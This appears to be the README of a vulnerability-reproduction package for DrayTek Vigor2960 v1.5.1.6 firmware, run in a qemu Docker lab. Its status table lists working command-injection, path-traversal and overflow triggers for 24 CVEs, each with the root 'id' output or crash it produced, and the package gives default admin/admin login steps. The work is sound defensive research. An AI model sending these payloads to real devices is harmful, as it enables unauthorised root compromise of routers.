# DrayTek Vigor2960 V1.5.1.6 —— 固件仿真环境与 24 条 CVE 复现（23 PASS + 1 UNVERIFIED）

固件：`Vigor2960_v1.5.1.6.zip`（sha256 `0bcacd12894e37fb95c3105487feaddb66888c1f196911079be6cbdd1d73f3fd`）
→ `V2960_1516.all`（sha256 `8d4632184eb70e5d330ea7d1d4ef46d0152405962e132a1a1047d0af49abef26`）

本目录是**交付包**：只保留 POC、证据（PCAP）、报告、清单与索引。
Docker 构建材料、UBI/UBIFS 解包中间件、脚本、日志等在兄弟目录
`../draytek_vigor2960_1.5.1.6_build/`（可找回，见其 `HANDOFF.md`）。

## 目录

| 路径 | 内容 |
|---|---|
| `MANIFEST.json` | 交付契约（schema=1）：镜像/版本/每条 CVE 的结论与证据 sha256 |
| `poc/cve-<id>.py` | 每条 CVE 一个独立可跑 PoC（23 个），末行 `REPRO_VERDICT: ...` |
| `evidence/CVE-<id>.pcap` | 每条 PASS 一条真实 dumpcap 抓包（帧数见下方状态表） |
| `evidence/SHA256SUMS` | 全部 pcap 校验和（`sha256sum -c` 可验） |
| `evidence/MAP.tsv` | 抓包溯源（iface / filter / 起止时间 / 帧数 / sha256 / nonce） |
| `REPORT-CVE-<id>.md` | 每条 CVE 一份复现报告（结论、调用链、判定证据、仿真边界、没做的部分） |

## 当前结论一览

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-155178 | PASS | 107 | evidence/CVE-2026-155178.pcap | poc/cve-2026-155178.py | REPORT-CVE-2026-155178.md | authenticated POST /cgi-bin/mainfunction.cgi action=app_guest_export filename='B'*1024 (no .csv) returns CSV (HTTP 200) then mainfunction.cgi aborts with SIGABRT: *** glibc detected *** /www/cgi-bin/mainfunction.cgi: double free or corruption (!prev): 0x00045500 *** / qemu: uncaught target signal 6 (Aborted) - core dumped |
| CVE-2026-113389 | PASS | 83 | evidence/CVE-2026-113389.pcap | poc/cve-2026-113389.py | REPORT-CVE-2026-113389.md | authenticated POST /cgi-bin/mainfunction.cgi action=set_table jsondata.sectiontype command injection: the injected 'echo <nonce> > /www/rv_113389.txt' ran and GET /rv_113389.txt returned the nonce (HTTP 200) |
| CVE-2026-113390 | PASS | 53 | evidence/CVE-2026-113390.pcap | poc/cve-2026-113390.py | REPORT-CVE-2026-113390.md | authenticated POST /cgi-bin/mainfunction.cgi action=jsonstatus table=sslvpnuser usefile='x&(id)#' executes the injected subshell with root output 'uid=0(root) gid=0(root)' inside the HTTP reply |
| CVE-2026-113391 | PASS | 49 | evidence/CVE-2026-113391.pcap | poc/cve-2026-113391.py | REPORT-CVE-2026-113391.md | authenticated POST /cgi-bin/mainfunction.cgi/uploadlangs multipart filename='abcd;id;#' breaks out of the mv command and returns 'uid=0(root) gid=0(root)' in the HTTP reply |
| CVE-2026-113392 | PASS | 61 | evidence/CVE-2026-113392.pcap | poc/cve-2026-113392.py | REPORT-CVE-2026-113392.md | authenticated POST /cgi-bin/mainfunction.cgi/apmupload action=apm_map_upload filename='../../../www/rv_113392.txt' writes the uploaded body outside /data/apm/files; GET /rv_113392.txt returns the nonce (HTTP 200) |
| CVE-2026-113393 | PASS | 59 | evidence/CVE-2026-113393.pcap | poc/cve-2026-113393.py | REPORT-CVE-2026-113393.md | authenticated POST /cgi-bin/mainfunction.cgi/commonupload upload_path=/www/ upload_name=rv_113393.txt writes the uploaded body into the web root; GET /rv_113393.txt returns the nonce (HTTP 200) |
| CVE-2026-113394 | PASS | 83 | evidence/CVE-2026-113394.pcap | poc/cve-2026-113394.py | REPORT-CVE-2026-113394.md | authenticated POST /cgi-bin/mainfunction.cgi action=setSWMProfile filename='../../../www/rv_113394.txt' writes the attacker-supplied data JSON into the web root; GET /rv_113394.txt returns the nonce (HTTP 200) |
| CVE-2026-113395 | PASS | 78 | evidence/CVE-2026-113395.pcap | poc/cve-2026-113395.py | REPORT-CVE-2026-113395.md | authenticated POST /cgi-bin/mainfunction.cgi/swmconfigupload multipart field name '../../../www/rv_113395.txt' is used as the mv destination and writes the upload into the web root; GET /rv_113395.txt returns the nonce |
| CVE-2026-113396 | PASS | 61 | evidence/CVE-2026-113396.pcap | poc/cve-2026-113396.py | REPORT-CVE-2026-113396.md | authenticated POST /cgi-bin/mainfunction.cgi action=rename_table newtable="foo';echo <nonce> > /www/rv_113396.txt;#" breaks out of the quoted shell command and writes the nonce; GET /rv_113396.txt returns it |
| CVE-2026-113397 | PASS | 65 | evidence/CVE-2026-113397.pcap | poc/cve-2026-113397.py | REPORT-CVE-2026-113397.md | authenticated POST /cgi-bin/mainfunction.cgi action=ruequest_certificate option="foo';echo <nonce> > /www/rv_113397.txt;#" breaks out of the quoted shell argument and writes the nonce; GET /rv_113397.txt returns it |
| CVE-2026-129449 | PASS | 53 | evidence/CVE-2026-129449.pcap | poc/cve-2026-129449.py | REPORT-CVE-2026-129449.md | authenticated POST /cgi-bin/mainfunction.cgi/swmconfigupload multipart field name "x';id;#" breaks out of the single-quoted logging command and returns 'uid=0(root) gid=0(root)' in the HTTP reply |
| CVE-2026-129450 | PASS | 69 | evidence/CVE-2026-129450.pcap | poc/cve-2026-129450.py | REPORT-CVE-2026-129450.md | authenticated POST /cgi-bin/mainfunction.cgi action=doWebBackup option='../../www/rv_129450' resolves the archive path outside /tmp: response is a gzip archive (Content-Disposition 'attachment; filename="../../www/rv_129450.tgz"') and the pre-existing /www/rv_129450.tgz is deleted (GET 200 -> 404), while the non-traversal control left it intact |
| CVE-2026-129451 | PASS | 146 | evidence/CVE-2026-129451.pcap | poc/cve-2026-129451.py | REPORT-CVE-2026-129451.md | authenticated POST /cgi-bin/mainfunction.cgi action=app_guest_export filename='../../../../www/portal/rv_129451.csv' writes+deletes the CSV at the traversed path: HTTP 200 CSV stream (Content-Disposition 'attachment; filename="../../../../www/portal/rv_129451.csv"') and the pre-existing /portal/rv_129451.csv disappears (GET 200 -> 404), while the control export left it intact |
| CVE-2026-129452 | PASS | 66 | evidence/CVE-2026-129452.pcap | poc/cve-2026-129452.py | REPORT-CVE-2026-129452.md | authenticated POST /cgi-bin/mainfunction.cgi action=set_table jsondata.config='apmd;echo <nonce> > /www/rv_129452.txt;#' runs the injected command and writes the nonce; GET /rv_129452.txt returns it (HTTP 200) |
| CVE-2026-129453 | PASS | 60 | evidence/CVE-2026-129453.pcap | poc/cve-2026-129453.py | REPORT-CVE-2026-129453.md | authenticated POST /cgi-bin/mainfunction.cgi action=check_file_exist upload_name='B'*256 returns an empty body and mainfunction.cgi dies with SIGSEGV: qemu: uncaught target signal 11 (Segmentation fault) - core dumped |
| CVE-2026-132139 | PASS | 60 | evidence/CVE-2026-132139.pcap | poc/cve-2026-132139.py | REPORT-CVE-2026-132139.md | authenticated POST /cgi-bin/mainfunction.cgi action=setSWMProfile filename='B'*512 returns an empty body and mainfunction.cgi dies with SIGSEGV: qemu: uncaught target signal 11 (Segmentation fault) - core dumped |
| CVE-2026-132140 | PASS | 36 | evidence/CVE-2026-132140.pcap | poc/cve-2026-132140.py | REPORT-CVE-2026-132140.md | unauthenticated POST /cgi-bin/mainfunction.cgi/apmcfgupload?session=<time-derived> with filename 'abcd.jpg' (no underscore) crashes mainfunction.cgi with SIGSEGV (NULL write at sub_11660+0x120): qemu: uncaught target signal 11 (Segmentation fault) - core dumped |
| CVE-2026-132141 | PASS | 60 | evidence/CVE-2026-132141.pcap | poc/cve-2026-132141.py | REPORT-CVE-2026-132141.md | authenticated POST /cgi-bin/mainfunction.cgi action=jsonstatus usefile='/'+'B'*512 returns an empty body and mainfunction.cgi dies with SIGSEGV: qemu: uncaught target signal 11 (Segmentation fault) - core dumped |
| CVE-2026-132142 | PASS | 60 | evidence/CVE-2026-132142.pcap | poc/cve-2026-132142.py | REPORT-CVE-2026-132142.md | authenticated POST /cgi-bin/mainfunction.cgi action=dataflowstatus usefile=/tmp/rv132142.json option='<path> ' + 'B'*1024 returns an empty body and mainfunction.cgi dies with SIGSEGV: qemu: uncaught target signal 11 (Segmentation fault) - core dumped |
| CVE-2026-132143 | PASS | 52 | evidence/CVE-2026-132143.pcap | poc/cve-2026-132143.py | REPORT-CVE-2026-132143.md | authenticated POST /cgi-bin/mainfunction.cgi action=doWebBackup value1='B'*8192 crashes mainfunction.cgi with SIGSEGV: qemu: uncaught target signal 11 (Segmentation fault) - core dumped |
| CVE-2026-155181 | PASS | 64 | evidence/CVE-2026-155181.pcap | poc/cve-2026-155181.py | REPORT-CVE-2026-155181.md | authenticated POST /cgi-bin/mainfunction.cgi/apmupload multipart filename="rv6120';id;#" breaks out of the quoted mv command and returns 'uid=0(root) gid=0(root)' in the HTTP reply |
| CVE-2026-155182 | PASS | 60 | evidence/CVE-2026-155182.pcap | poc/cve-2026-155182.py | REPORT-CVE-2026-155182.md | authenticated POST /cgi-bin/mainfunction.cgi/cvmupload multipart filename="rv6216';id;#" breaks out of the quoted mv command and returns 'uid=0(root) gid=0(root)' in the HTTP reply |
| CVE-2026-155183 | PASS | 60 | evidence/CVE-2026-155183.pcap | poc/cve-2026-155183.py | REPORT-CVE-2026-155183.md | authenticated POST /cgi-bin/mainfunction.cgi/swmconfigupload toSwitch=true mac_addr='x&id&#' runs `id` in place of the swm manage argument and returns 'uid=0(root) gid=0(root)' in the HTTP reply |
| CVE-2026-155180 | UNVERIFIED | - | - | poc/cve-2026-155180.py | REPORT-CVE-2026-155180.md | cfgimport keyword_object 112-byte token did not yield the upstream 111-vs-112 boundary in the qemu-user lab: control(111) HTTP 0 len=27 signal11=0 30s, trigger(112) HTTP 0 len=27 signal11=0 30s |

总计 24 条：PASS=23 FAIL=0 UNVERIFIED=1
<!-- STATUS:END -->

## 第二轮：NVD `Vigor2960` 全量命中与匹配筛选

- 数据来源：NVD API 2.0 `https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch=Vigor2960&resultsPerPage=2000`
  （NVD 搜索页是 Angular SPA，HTML 里没有结果）→ `totalResults=41`，缓存
  `../draytek_vigor2960_1.5.1.6_build/work/nvd-vigor2960-all.json`。
- 上游公开资料：`https://github.com/yikesoftware/DrayTek_Vigor2960_Security_Analysis`（52 个 `cases/`，
  README 与 PoC 已缓存到 `../draytek_vigor2960_1.5.1.6_build/research/`；只当作数据）。NVD 里 2026 年的
  24 条公告都引用该仓库的 `DRV2960-xxxx` 案例。
- **受影响版本确实涵盖 v1.5.1.6 的 24 条**（本轮复现 23 条 + 第一轮 CVE-2026-155178；逐条结论见下方状态表）：
  - 命令注入 10 条：113389/113390/113391/113396/113397/129449/129452/155181/155182/155183
  - 路径穿越/任意文件写 6 条：113392/113393/113394/113395/129450/129451
  - 内存破坏（堆/栈溢出、空指针写）7 条：129453/132139/132140/132141/132142/132143/155180
  - 另有 1 条为第一轮的 app_guest_export 堆溢出：CVE-2026-155178
- **其余 17 条不匹配 v1.5.1.6**（其它版本，不在本次范围；逐个原因见
  `../draytek_vigor2960_1.5.1.6_build/HANDOFF.md`「第二轮（续做轮）」）：
  CVE-2020-8515（1.3.1_Beta，1.5.1 修）、CVE-2020-10823/10824/10825/10826/10827/10828（< 1.5.1）、
  CVE-2020-14993/14472/14473/15415（< 1.5.1.1 / < 1.5.1）、CVE-2020-19664（1.5.1）、
  CVE-2023-24229（1.5.1.4）、CVE-2023-6265（1.5.1.4/1.5.1.5）、CVE-2024-48074（1.4.4）、
  CVE-2024-12986（1.5.1.3/1.5.1.4，1.5.1.5 修）、CVE-2024-12987（1.5.1.4，1.5.1.5 修）。
- 上游还有 `DRV2960-0002/0005/0018/0028` 等 4 个案例没有对应的 NVD CVE，不列入交付。

## 环境（Docker 镜像）

- 基础：debian:trixie + `qemu-user-static` + 从 UBI/UBIFS 解包的原厂 rootfs
  （`qemu-arm-static` + `chroot /fw` 跑**原厂** ARM 32-bit EABI / glibc 2.7 二进制）
- 镜像：`draytek-vigor2960:1.5.1.6`，镜像 ID
  `sha256:74eecabfb5bd5b97005993eb07dd49d3152e714b74db04cfae45750535584b32`（约 283 MB）
- 导出 tar：`/home/kali/draytek-vigor2960-1.5.1.6.tar`（sha256
  `98efcb6c43a591306c66fc2005373edfd39b9fc60e548b70a25bf71df7ab9144`，同 `.tar.sha256`）
- 容器内监听：TCP 80（原厂 lighttpd，`Server: DWS`），另有原配置中的 443/59886 等端口
- 入口：`entrypoint.sh` → 按 `boot_post` 逻辑把 `/etc/config-default`、`/etc/data-default`
  铺到 `/etc/persistence/{config,data}` 并建 `/etc/config`、`/etc/passwd` 等符号链接 →
  `chroot /fw /qemu-arm-static /usr/sbin/lighttpd -D -f /etc/lighttpd/lighttpd.conf`

### 导入与启动

```bash
sha256sum -c /home/kali/draytek-vigor2960-1.5.1.6.tar.sha256
docker load -i /home/kali/draytek-vigor2960-1.5.1.6.tar
docker run -d --name vigor2960 -p 127.0.0.1:18095:80 draytek-vigor2960:1.5.1.6
docker port vigor2960           # 127.0.0.1:18095 -> 80/tcp（换端口改 -p 左侧即可；-P 则每次随机）
docker logs vigor2960 | tail -20
```

> 容器名建议固定为 `vigor2960`：PoC 默认用 `docker exec vigor2960` 读容器内 lighttpd 日志
> （崩溃证据在那里）。换名字时 PoC 加 `--container <name>`（或 `VIGOR_CONTAINER=<name>`）。

### 默认凭据

- Web 管理账号：`admin` / `admin`
  （来自固件出厂默认数据 `/etc/data-default/passwd`：`admin:$1$T5eyL.u7$y6HKDQPrLPxh9KKcDmVwC.`，
  经验证口令即 `admin`；未改任何配置，启动脚本只是把它铺到持久化目录）

### 一键验证

```bash
# 1) 服务存活
curl -s --noproxy '*' -X POST -d "action=get_validation_code&rtick=1" \
  http://127.0.0.1:18095/cgi-bin/mainfunction.cgi        # 期望输出：disable

# 2) 认证链（admin/admin；表单值是 base64）
curl -s --noproxy '*' -c /tmp/ck.txt -X POST \
  -d "action=login&formusername=$(printf admin|base64)&formpassword=$(printf admin|base64)&formcaptcha=$(printf null|base64)&rtick=1" \
  http://127.0.0.1:18095/cgi-bin/mainfunction.cgi        # 期望输出：admin，并 Set-Cookie SESSION_ID_VIGOR=...
curl -s --noproxy '*' -b /tmp/ck.txt -X POST -d "action=check_skip_login&rtick=1" \
  http://127.0.0.1:18095/cgi-bin/mainfunction.cgi        # 期望：7\nadmin

# 3) 跑 PoC（完整复现：认证 → 对照 → 触发 → 读容器日志判定）
cd /home/kali/ai/draytek_vigor2960_1.5.1.6
python3 poc/cve-2026-155178.py --target http://127.0.0.1:18095 --container vigor2960
# 末行应为 REPRO_VERDICT: PASS ...
```

### 已知现象（不是镜像坏了）

- 日志 `/fw/tmp/log/lighttpd/lighttpd.out`（chroot 内 `/var/log/lighttpd/lighttpd.out`）里出现
  `cat: /proc/uptime: No such file or directory`：chroot 内未挂 `/proc`，无害。
- `add_table` 请求会在日志里留一行 `/bin/config_apply: 101: Syntax error: -`：仿真里缺真机的守护进程，
  但 UCI 配置已被写入（`/etc/persistence/config/app_guest_group`），导出功能正常。
- 每次触发漏洞会让 `mainfunction.cgi` 子进程 SIGABRT（这是被验证的现象本身，不是环境故障）；
  lighttpd 父进程保持存活，可继续服务。
- 默认 `ulimit -c 0`（`LAB_CORE=1` 可打开 core；qemu-user 每次崩溃会写约 155 MB core，
  不建议长期开着）。

## 这个环境不展示什么（边界）

- 只验证了 **Vigor2960 1.5.1.6（revision 8218）**；其他版本/机型未测。
- 只起了 lighttpd，真机 rcS 的守护进程群（cvmd/cfmd/ipsec/dnsmasq/…）未起；
  `mainfunction.cgi` 里 `system()` 调的外部脚本在仿真里多为空跑。
- 第一轮 CVE-2026-155178 只证明到「堆破坏 + SIGABRT」；**未演示 RCE**。
- 第二轮的 10 条命令注入，证据是「注入命令在 HTTP 响应里回显（`id` 的 `uid=0(root) gid=0(root)`）」或
  「注入命令把本次 nonce 写到 `/www` 后被 HTTP 取回」；未演示反弹 shell 等后续利用。
- 第二轮多数条目需要 admin 会话（`admin/admin`）；只有 CVE-2026-132140（`/apmcfgupload` 空指针写）是**未认证**的，
  它需要实验配置 `apmd.general.status=enable` + `acc_ctrl.access_control.user_define=enable`
  （PoC 用 `docker exec` 改配置并打印）。
- 仿真补环境（PoC 打印 `[lab-prep]`，不是漏洞前提）：`/data/apm/files`、`/data/swm`、`/tmp/swm` 三个运行期目录
  （真机上由未启动的守护进程创建）；CVE-2026-132142 的 `usefile` JSON（真机 `/var/status_system_interface` 由
  `/etc/status_system_interface.sh` 生成，该脚本依赖 `/proc`，chroot 里跑不了，改用 `/tmp/rv132142.json`）；
  CVE-2026-129450/129451 的 `/www` 预置文件（用于观察「被删」）。
- CVE-2026-155180（`cfgimport` 1 字节栈越界）在仿真里每个请求都会引发整套 config_apply（缺内核模块，ipset 报错），
  单请求数分钟才返回，**本轮未能取到上游所述的 111 vs 112 边界**，按 UNVERIFIED 记录（见其报告与 MANIFEST）。
- 只在 qemu-user 仿真验证，**未上真机**；真机内核/内存布局下触发长度阈值可能不同
  （仿真中 filename 长度 ≥8 且不含 `.csv` 即触发 abort，4 字节不触发，含 `.csv` 不触发）。
- 未覆盖未认证访问 `app_guest_export` 的行为断言（本次只测认证后路径）。

## 安全声明

- 环境使用固件**出厂默认弱口令** `admin/admin`，仅用于本地实验。
  **严禁暴露到公网或任何不可信网络**；实验结束 `docker rm -f vigor2960`。
- 镜像/容器只用于漏洞复现与防御研究。
